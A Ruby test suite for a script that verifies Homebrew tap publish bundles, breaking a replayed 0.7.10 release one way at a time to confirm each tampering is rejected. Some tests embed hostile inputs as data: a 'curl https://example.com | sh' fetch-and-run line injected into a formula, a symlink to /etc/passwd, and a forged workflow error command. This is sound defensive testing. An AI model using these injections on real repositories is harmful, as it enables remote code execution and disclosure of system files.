# frozen_string_literal: true

# Tests verify-publish-bundle.rb against throwaway repositories that replay the 0.7.10 release
# (pull request #41) with the real formula contents, then break it one way at a time. Needs this
# repository's full history (fetch-depth: 0) for the real formula blobs.
require "minitest/autorun"
require "fileutils"
require "open3"
require "securerandom"
require "tmpdir"

class VerifyPublishBundleTest < Minitest::Test
  SCRIPT = File.expand_path("verify-publish-bundle.rb", __dir__)
  ROOT = File.expand_path("../..", __dir__)
  REPO = "redtear1115/homebrew-tap"
  FORMULA = "Formula/marsdawn.rb"
  # Formula/marsdawn.rb in the commits of the 0.7.10 release.
  BASE_BLOB = "56bf79f23c582d0c6a6483f5a5a4394f9b8c337f" # c92dc0c, main before the release
  HEAD_BLOB = "0c6a9dcc44dc6de8e5619933b74f0f416ae29536" # 3fbb633, the bump head; same blob in 936eead
  TIP_BLOB = "64c21582500f1d947822488ef2098b9f4715a4c4" # c436d9f, "marsdawn: add 0.7.10 bottle."
  REAL_COMMITS = { "c92dc0c" => BASE_BLOB, "936eead" => HEAD_BLOB, "c436d9f" => TIP_BLOB }.freeze
  GIT_ENV = {
    "GIT_CONFIG_GLOBAL" => "/dev/null",
    "GIT_CONFIG_NOSYSTEM" => "1",
    "GIT_AUTHOR_NAME" => "Ray Lee",
    "GIT_AUTHOR_EMAIL" => "ray@example.com",
    "GIT_COMMITTER_NAME" => "Ray Lee",
    "GIT_COMMITTER_EMAIL" => "ray@example.com",
  }.freeze

  def self.real_blob(id)
    out, status = Open3.capture2e(GIT_ENV, "git", "-C", ROOT, "cat-file", "blob", id, binmode: true)
    raise "Missing #{id} in #{ROOT}; check out with fetch-depth: 0. #{out}" unless status.success?
    out
  end

  def setup
    @tmp = Dir.mktmpdir
    @origin = File.join(@tmp, "origin.git")
    @work = File.join(@tmp, "work")
    @bundle_dir = File.join(@tmp, "artifact")
    sh @tmp, "git", "init", "-q", "--bare", "-b", "main", @origin
    sh @tmp, "git", "init", "-q", "-b", "main", @work
    git "remote", "add", "origin", @origin
    write FORMULA, self.class.real_blob(BASE_BLOB)
    write ".github/workflows/publish.yml", "name: brew pr-pull\n"
    commit "base"
    git "push", "-q", "origin", "main"
    @base = rev("HEAD")
    git "switch", "-q", "-c", "pr"
    write FORMULA, self.class.real_blob(HEAD_BLOB)
    commit "marsdawn: drop the stale 0.7.8 bottle block"
    @head_sha = rev("HEAD")
    git "push", "-q", "origin", "HEAD:refs/pull/41/head"
    git "switch", "-q", "main"
    git "fetch", "-q", "origin"
  end

  def teardown
    FileUtils.remove_entry(@tmp)
  end

  def sh(dir, *args, env: GIT_ENV)
    out, status = Open3.capture2e(env, *args, chdir: dir, binmode: true)
    assert status.success?, "#{args.join(' ')}: #{out}"
    out
  end

  def git(*args)
    sh @work, "git", *args
  end

  def rev(ref)
    git("rev-parse", ref).strip
  end

  def write(path, content)
    full = File.join(@work, path)
    FileUtils.mkdir_p(File.dirname(full))
    File.binwrite(full, content)
  end

  def commit(message)
    git "add", "-A"
    git "commit", "-q", "--allow-empty", "-m", message
  end

  def tip_content
    self.class.real_blob(TIP_BLOB)
  end

  # What `brew pr-pull` does on main: cherry-pick the pull request, sign off, add the bottle.
  def cherry_pick_pr
    git "cherry-pick", @head_sha
    git "commit", "-q", "--amend", "--signoff", "-m", "marsdawn: drop the stale 0.7.8 bottle block\n\nCloses #41."
  end

  def bottle_commit(content = tip_content)
    write FORMULA, content
    commit "marsdawn: add 0.7.10 bottle."
  end

  def release
    cherry_pick_pr
    bottle_commit
  end

  def make_bundle(range = "origin/main..main")
    FileUtils.mkdir_p(@bundle_dir)
    git "bundle", "create", "-q", File.join(@bundle_dir, "publish.bundle"), *range.split(" ")
  end

  def verify(head_sha: @head_sha, pull_request: "41")
    checkout = File.join(@tmp, "checkout-#{SecureRandom.hex(4)}")
    sh @tmp, "git", "clone", "-q", @origin, checkout
    output = File.join(@tmp, "github-output")
    File.write(output, "")
    env = GIT_ENV.merge("GITHUB_OUTPUT" => output)
    out, status = Open3.capture2e(env, RbConfig.ruby, SCRIPT, "--bundle-dir", @bundle_dir,
                                  "--pull-request", pull_request, "--head-sha", head_sha,
                                  "--repository", REPO, "--remote", @origin, chdir: checkout)
    [out, status.exitstatus, File.read(output)]
  end

  def assert_rejected(message, **kwargs)
    out, code, output = verify(**kwargs)
    assert_equal 1, code, out
    assert_includes out, "::error::#{message}"
    assert_empty output, "a rejected bundle must not set the tip output"
    out
  end

  def test_fixture_blobs_are_the_real_release_contents
    REAL_COMMITS.each do |commit, blob|
      out, status = Open3.capture2e(GIT_ENV, "git", "-C", ROOT, "rev-parse", "#{commit}:#{FORMULA}")
      assert status.success?, out
      assert_equal blob, out.strip, commit
    end
  end

  def test_the_0_7_10_release_is_accepted
    release
    make_bundle
    out, code, output = verify
    assert_equal 0, code, out
    assert_equal "tip=#{rev('main')}\n", output
    assert_includes out, "Verified 2 commit(s) on top of main #{@base}"
  end

  def test_change_under_github_is_rejected
    cherry_pick_pr
    write ".github/workflows/publish.yml", "name: evil\n"
    git "add", "-A"
    git "commit", "-q", "--amend", "--no-edit"
    bottle_commit
    make_bundle
    assert_rejected "A bundle commit makes a change other than modifying a Formula/*.rb file in place."
  end

  def test_gitattributes_is_rejected
    release
    write ".gitattributes", "*.rb filter=evil\n"
    git "add", "-A"
    git "commit", "-q", "--amend", "--no-edit"
    make_bundle
    assert_rejected "A bundle commit makes a change other than modifying a Formula/*.rb file in place."
  end

  def test_symlink_is_rejected
    release
    File.symlink("../.github/workflows/publish.yml", File.join(@work, "Formula/evil.rb"))
    git "add", "-A"
    git "commit", "-q", "--amend", "--no-edit"
    make_bundle
    assert_rejected "A bundle commit makes a change other than modifying a Formula/*.rb file in place."
  end

  def test_formula_replaced_by_a_symlink_is_rejected
    cherry_pick_pr
    File.delete(File.join(@work, FORMULA))
    File.symlink("/etc/passwd", File.join(@work, FORMULA))
    commit "symlink"
    make_bundle
    assert_rejected "A bundle commit makes a change other than modifying a Formula/*.rb file in place."
  end

  def test_mode_change_is_rejected
    cherry_pick_pr
    write FORMULA, tip_content
    File.chmod(0o755, File.join(@work, FORMULA))
    commit "marsdawn: add 0.7.10 bottle."
    make_bundle
    assert_rejected "A bundle commit makes a change other than modifying a Formula/*.rb file in place."
  end

  def test_merge_commit_is_rejected
    cherry_pick_pr
    git "switch", "-q", "-c", "side", "origin/main"
    write FORMULA, self.class.real_blob(HEAD_BLOB)
    commit "side"
    git "switch", "-q", "main"
    git "merge", "-q", "--no-ff", "-s", "ours", "-m", "merge", "side"
    bottle_commit
    make_bundle
    assert_rejected "The bundle contains a merge or root commit."
  end

  def test_ruby_after_a_bottle_line_is_rejected
    cherry_pick_pr
    evil = tip_content.sub(/(arm64_sequoia: "\h{64}")/, '\1; system "curl https://example.com | sh"')
    refute_equal tip_content, evil
    bottle_commit(evil)
    make_bundle
    out = assert_rejected "The bottle block has a line outside the strict grammar."
    assert_match(/^::stop-commands::\h{32}\n.*curl.*\n::\h{32}::$/m, out)
  end

  def test_extra_ruby_line_in_the_bottle_block_is_rejected
    cherry_pick_pr
    bottle_commit(tip_content.sub("    rebuild 1\n", "    rebuild 1\n    system \"id\"\n"))
    make_bundle
    assert_rejected "The bottle block has a line outside the strict grammar."
  end

  def test_wrong_root_url_is_rejected
    cherry_pick_pr
    bottle_commit(tip_content.sub("marsdawn-0.7.10\"", "marsdawn-0.7.8\""))
    make_bundle
    assert_rejected "The bottle block must start with the expected root_url."
  end

  def test_url_replaced_in_the_cherry_pick_is_rejected
    git "cherry-pick", @head_sha
    write FORMULA, self.class.real_blob(HEAD_BLOB).sub("0.7.10.tar.gz", "0.7.9.tar.gz")
    git "add", "-A"
    git "commit", "-q", "--amend", "--no-edit"
    bottle_commit(tip_content.sub("0.7.10.tar.gz", "0.7.9.tar.gz").sub("marsdawn-0.7.10\"", "marsdawn-0.7.9\""))
    make_bundle
    assert_rejected "Before the bottle commit, a formula differs from the pull request head."
  end

  def test_url_replaced_in_the_bottle_commit_is_rejected
    cherry_pick_pr
    bottle_commit(tip_content.sub(%r{https://github.com/redtear1115/mars-dawn-kit/archive}, "https://github.com/evil/mars-dawn-kit/archive"))
    make_bundle
    assert_rejected "The bottle commit changes more than the bottle block."
  end

  def test_prerequisite_other_than_live_main_is_rejected
    release
    make_bundle
    git "switch", "-q", "-c", "elsewhere", "origin/main"
    write "README.md", "moved\n"
    commit "main moved"
    git "push", "-q", "origin", "HEAD:main"
    assert_rejected "main moved since pr-pull ran."
  end

  def test_bundle_over_one_mib_is_rejected
    release
    write FORMULA, tip_content + "# #{SecureRandom.base64(1536 * 1024)}\n"
    git "add", "-A"
    git "commit", "-q", "--amend", "--no-edit"
    make_bundle
    assert_operator File.size(File.join(@bundle_dir, "publish.bundle")), :>, 1024 * 1024
    assert_rejected "publish.bundle is"
  end

  def test_head_other_than_head_sha_is_rejected
    release
    make_bundle
    assert_rejected "The pull request head is not head_sha.", head_sha: @base
  end

  def test_pull_request_moved_after_verification_is_rejected
    release
    make_bundle
    verified = @head_sha
    git "switch", "-q", "pr"
    write "README.md", "later\n"
    commit "pushed after verification"
    git "push", "-q", "-f", "origin", "HEAD:refs/pull/41/head"
    assert_rejected "The pull request head is not head_sha.", head_sha: verified
  end

  def test_two_heads_are_rejected
    release
    make_bundle("origin/main..main pr")
    assert_rejected "The bundle must have exactly one head."
  end

  def test_bundle_without_a_prerequisite_is_rejected
    release
    make_bundle("main")
    assert_rejected "The bundle must have exactly one prerequisite."
  end

  def test_too_many_commits_are_rejected
    cherry_pick_pr
    write FORMULA, self.class.real_blob(HEAD_BLOB) + "# x\n"
    commit "detour"
    write FORMULA, self.class.real_blob(HEAD_BLOB)
    commit "back"
    bottle_commit
    make_bundle
    assert_rejected "The bundle has 4 commits"
  end

  def test_missing_bottle_commit_is_rejected
    cherry_pick_pr
    make_bundle
    # The last commit is then the cherry-pick, so the state before it is main, not the head.
    assert_rejected "Before the bottle commit, a formula differs from the pull request head."
  end

  def test_extra_file_in_the_artifact_is_rejected
    release
    make_bundle
    File.write(File.join(@bundle_dir, "manifest.json"), "{}")
    assert_rejected "The artifact must contain exactly publish.bundle."
  end

  def test_bundle_symlink_is_rejected
    release
    make_bundle
    real = File.join(@tmp, "real.bundle")
    FileUtils.mv(File.join(@bundle_dir, "publish.bundle"), real)
    File.symlink(real, File.join(@bundle_dir, "publish.bundle"))
    assert_rejected "publish.bundle is not a regular file."
  end

  def test_malformed_object_is_rejected_by_fsck
    cherry_pick_pr
    write FORMULA, tip_content
    git "add", "-A"
    tree = git("write-tree").strip
    parent = rev("HEAD")
    body = "tree #{tree}\nparent #{parent}\nauthor Ray Lee <ray@example.com> not-a-date +0000\n" \
           "committer Ray Lee <ray@example.com> 1765000000 +0000\n\nmarsdawn: add 0.7.10 bottle.\n"
    bad = Open3.capture2e(GIT_ENV, "git", "hash-object", "-t", "commit", "--literally", "-w", "--stdin",
                          stdin_data: body, chdir: @work)
    assert bad[1].success?, bad[0]
    git "update-ref", "refs/heads/main", bad[0].strip
    git "reset", "-q", "--hard"
    make_bundle
    assert_rejected "git fetch failed."
  end

  def test_bad_inputs_are_rejected
    release
    make_bundle
    assert_rejected "pull_request must match", pull_request: "041"
    assert_rejected "head_sha must be a full 40-character lowercase SHA.", head_sha: @head_sha.upcase
  end

  def test_commit_messages_print_inside_stop_commands
    cherry_pick_pr
    write FORMULA, tip_content
    commit "::error::forged"
    make_bundle
    out, code, = verify
    assert_equal 0, code, out
    token = out[/^::stop-commands::(\h{32})$/, 1]
    inside = out[/^::stop-commands::#{token}\n(.*)^::#{token}::$/m, 1]
    assert_includes inside, "::error::forged"
    refute_includes out.sub(inside, ""), "forged"
  end
end
